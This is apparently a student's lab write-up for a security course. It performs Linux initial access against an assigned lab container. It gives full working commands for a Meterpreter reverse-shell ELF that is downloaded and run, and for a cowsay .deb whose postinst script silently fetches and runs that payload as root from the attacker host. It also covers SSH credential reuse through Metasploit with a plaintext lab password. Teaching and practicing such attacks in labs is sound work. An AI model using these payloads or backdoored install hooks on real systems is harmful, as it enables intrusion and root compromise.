# SEC-335 Initial Access on Linux
 
This lab takes the initial access methods from the Windows modules and does them on Linux. I worked from my Kali VM against my assigned container, ws-21. There are three parts: a backdoored ELF caught in Meterpreter, a .deb package with a payload added to its install script, and reusing SSH credentials through Metasploit's ssh_login module. I tested all three on my own container and cleaned everything up afterward.
 
**Target container:** ws-21 (`192.168.77.50`)
**C2 / Kali:** `192.168.77.60`
**Access:** EasyTier VPN. The jump-box access was retired this module, so we connect from our Kali VMs and EasyTier puts Kali, the lab server, and the container on one `192.168.77.0/24` network.
**Callback port:** 4444 · **Staging port:** 8000
 
## Lesson 1: The lab, ground rules, and EasyTier
 
Access changed for this module. Instead of SSHing through a jump host, I put my Kali VM on the lab network with EasyTier. Once Kali was on the tunnel I could reach ws-21 at its 192.168.77.x address.
 
Install EasyTier on Kali:
```bash
curl -sSL "https://github.com/EasyTier/EasyTier/blob/main/script/install.sh?raw=true" -o /tmp/et-install.sh
sudo bash /tmp/et-install.sh install
```
 
The installer sets up a default `easytier@default` service on its own network and port. I replaced it with my course service file, which sets Kali to 192.168.77.60 on the ws-21 network and has the shared secret and the relay address:
```bash
sudo cp ~/Downloads/logan-savage-easytier.service /etc/systemd/system/easytier.service
sudo systemctl daemon-reload
sudo systemctl enable easytier.service
sudo systemctl start easytier.service
```
 
My service kept restarting and failing at first. `journalctl` showed `failed to listen on tcp://0.0.0.0:11010 - Address in use (os error 98)`. The installer's `easytier@default` was still running on port 11010, so my service couldn't bind it. Stopping that one fixed it:
```bash
sudo systemctl stop easytier@default
sudo systemctl disable easytier@default
sudo systemctl reset-failed easytier.service
sudo systemctl restart easytier.service
sudo easytier-cli peer
```
 
After that the peers showed up: Kali at 192.168.77.60, the lab server, and the other ws-21 machines.
 
<img width="1068" height="213" alt="01_lesson1_easytier_peers" src="https://github.com/user-attachments/assets/6ba86805-f23a-4cd2-bdfa-3d3fc56b5349" />

## Lesson 2: Backdoor an application (ELF)
 
The only thing that changes from the Windows version is the output format. It's `-f elf` instead of `-f exe` because ELF is the Linux executable format.
 
On Kali, generate the payload and start the staging server:
```bash
msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=192.168.77.60 LPORT=4444 -f elf -o backdoor
python3 -m http.server 8000
```
Handler, in a second Kali terminal:
```bash
msfconsole -q -x "use exploit/multi/handler; set payload linux/x64/meterpreter/reverse_tcp; set LHOST 192.168.77.60; set LPORT 4444; run"
```
On ws-21, download and run it:
```bash
curl http://192.168.77.60:8000/backdoor -o /tmp/backdoor
chmod +x /tmp/backdoor
/tmp/backdoor &
```
This opened Meterpreter session 1 (`192.168.77.60:4444 -> 192.168.77.50:50086`). It runs as tcarpenter, the account I launched the file under.
 
`hostname` and `whoami` don't work at the `meterpreter >` prompt. They aren't Meterpreter commands on Linux, so they come back as "Unknown command." I used `shell` to get a normal shell and ran them there. `hostname` returned ws-21 and `whoami` returned tcarpenter.
 
<img width="831" height="400" alt="02_lesson2_meterpreter_hostname" src="https://github.com/user-attachments/assets/bcb2dd0c-6b5c-4219-9f5f-1238386531ac" />
### Enumeration: which commands cross over
 
I ran six Meterpreter enumeration commands against the Linux session:
 
| Meterpreter command | Worked on Linux? | Notes |
|---|:--:|---|
| `sysinfo` | Y | Returned ws-21, Ubuntu 22.04, x64, Meterpreter x64/linux. Same as Windows. |
| `getuid` | Y | Server username: tcarpenter |
| `getpid` | Y | PID of the /tmp/backdoor process |
| `ps` | Y | Process list works, but the Path column is empty, so less detail than on Windows |
| `ipconfig` | Y | Shows lo, tun0 = 192.168.77.50 (the EasyTier tunnel), and eth0 = 192.168.200.31 |
| `hashdump` | N | Needs the priv extension. `load priv` fails with "not supported by this Meterpreter type (x64/linux)". It's Windows only. |
 
Five of the six work. The ones that read info from the payload itself run the same on Linux. hashdump is the one that doesn't, because it depends on the priv extension and that only exists for Windows Meterpreter.
 
<img width="344" height="111" alt="03_lesson2_enum_1_sysinfo_getuid_getpid" src="https://github.com/user-attachments/assets/14144880-e66f-4d65-bbf8-05cce4ef563b" />

<img width="423" height="472" alt="03_lesson2_enum_2_ps" src="https://github.com/user-attachments/assets/ac39216d-d075-4a49-b210-bc15061abc54" />

<img width="620" height="115" alt="03_lesson2_enum_3_hashdump" src="https://github.com/user-attachments/assets/b4ed60bf-4692-4d32-b136-0588647f16fe" />

<img width="286" height="410" alt="03_lesson2_enum_4_ipconfig" src="https://github.com/user-attachments/assets/aa7201aa-37e1-47ea-a5f4-abe66447451d" />

## Lesson 3: Backdoor a .deb package
 
Debian packages can include maintainer scripts that run during installation. The postinst script runs as root when you install with `dpkg -i`, so anything I add to it runs as root too. I used cowsay because it's small and rebuilds fast.
 
On Kali, base64-encode the ELF so it moves across as text. The same :8000 server hands it out:
```bash
base64 backdoor > y.b
```
On ws-21, unpack the package, add the callback to postinst, rebuild, and install:
```bash
dpkg-deb -R cowsay_3.03+dfsg2-8_all.deb cowsay_mod
printf '#!/bin/sh\n' > cowsay_mod/DEBIAN/postinst
echo 'curl --silent http://192.168.77.60:8000/y.b 2>/dev/null | base64 -d > /dev/shm/runrun 2>/dev/null && chmod +x /dev/shm/runrun && /dev/shm/runrun >/dev/null 2>&1 &' >> cowsay_mod/DEBIAN/postinst
chmod 0755 cowsay_mod/DEBIAN/postinst
mv cowsay_3.03+dfsg2-8_all.deb cowsay_3.03+dfsg2-8_all.deb.bk
dpkg-deb -b cowsay_mod cowsay_3.03+dfsg2-8_all.deb
sudo dpkg -i cowsay_3.03+dfsg2-8_all.deb
```
 
The line in postinst pulls the base64 payload from Kali with curl and decodes it into /dev/shm/runrun. /dev/shm is in RAM, so the file never gets written to disk. `chmod +x` makes it executable. The `>/dev/null 2>&1` hides its output and the `&` runs it in the background so the install finishes right away.
 
The install printed the normal dpkg output (Unpacking, Setting up cowsay, Processing triggers) and nothing about the payload. The handler caught a new session, and this one came back as root @ ws-21 instead of tcarpenter, because the postinst ran as root. It's the same payload as Lesson 2 but with root this time, which is the reason a tampered package is worth it to an attacker.
 
[Task 3 Video](https://drive.google.com/file/d/1_lrTNOBBa98Kh1-2RcKWfC_Ip3PZddG4/view?usp=sharing)
 
<img width="723" height="451" alt="04b_lesson3_sessions_root_callback" src="https://github.com/user-attachments/assets/f1db4623-3c39-4f6f-9d5f-55a9847e290e" />

## Lesson 4: Stolen credentials (ssh_login)
 
This part reuses credentials I already have. I ran Metasploit's ssh_login module against ws-21 with a course account.
 
```
use auxiliary/scanner/ssh/ssh_login
show options
set RHOSTS 192.168.77.50
set RPORT 22
set USERNAME tcarpenter
set PASSWORD ChamplainPickles1
run
sessions
```
 
`run` logged in (`Success: 'tcarpenter:ChamplainPickles1'`) and opened session 4 as a shell. The `id` output confirms it's tcarpenter on ws-21 and in the sudo group. I ran `show options` first to check the required fields. My first try didn't open a session because I had RHOSTS pointed at the wrong address, so checking the options is worth doing.
 
<img width="722" height="542" alt="05_lesson4_ssh_login_sessions" src="https://github.com/user-attachments/assets/66ce811d-6737-453e-adf3-f63663e9463e" />

## Lesson 5: Verify, document, clean up
 
Verification checklist, all true on ws-21:
 
| Check | Result |
|---|---|
| ELF payload session | session 1, tcarpenter @ ws-21 |
| Enumeration table | six rows filled, 5 Y / 1 N |
| Backdoored .deb | install was silent, session came back as root |
| ssh_login session | session 4, shell as tcarpenter (sudo) |
| Payload removed | /dev/shm/runrun deleted |
| No strays | ps aux shows no payload processes |
 
Teardown:
```bash
# ws-21
sudo rm -f /dev/shm/runrun
ps aux | grep -iE 'runrun|backdoor' | grep -v grep || echo "No payload processes running"
sudo dpkg -r cowsay
rm -f /tmp/backdoor
# Kali (msfconsole)
sessions -K
jobs -K
```
 
<img width="708" height="162" alt="06_lesson5_cleanup_dev_shm" src="https://github.com/user-attachments/assets/cde8c9e4-3619-497b-a534-64997a6384dc" />

<img width="720" height="132" alt="06_lesson5_cleanup_no_strays" src="https://github.com/user-attachments/assets/4bbfb9a1-95b4-4c29-ad83-14cfdd467b1f" />

<img width="478" height="169" alt="06b_kali_teardown_sessions_jobs_killed" src="https://github.com/user-attachments/assets/7ef61b1a-5be4-410b-b36d-9be0f259777d" />

## Reflection
 
Most of my time on this lab went to the EasyTier setup, not the attacks. The service kept restarting and failing until I read through journalctl and found `Address in use (os error 98)`. The installer's default service was still holding port 11010, and once I stopped it everything connected. Reading the log down to the actual error line is what got me there instead of guessing.
 
The part that stuck with me from the three attacks is the difference in privileges. The ELF ran as tcarpenter because that's the account I started it with. The .deb gave me root without any extra effort, only because dpkg runs the postinst script as root during install. Same payload, different privilege level, and the only difference was how it got executed.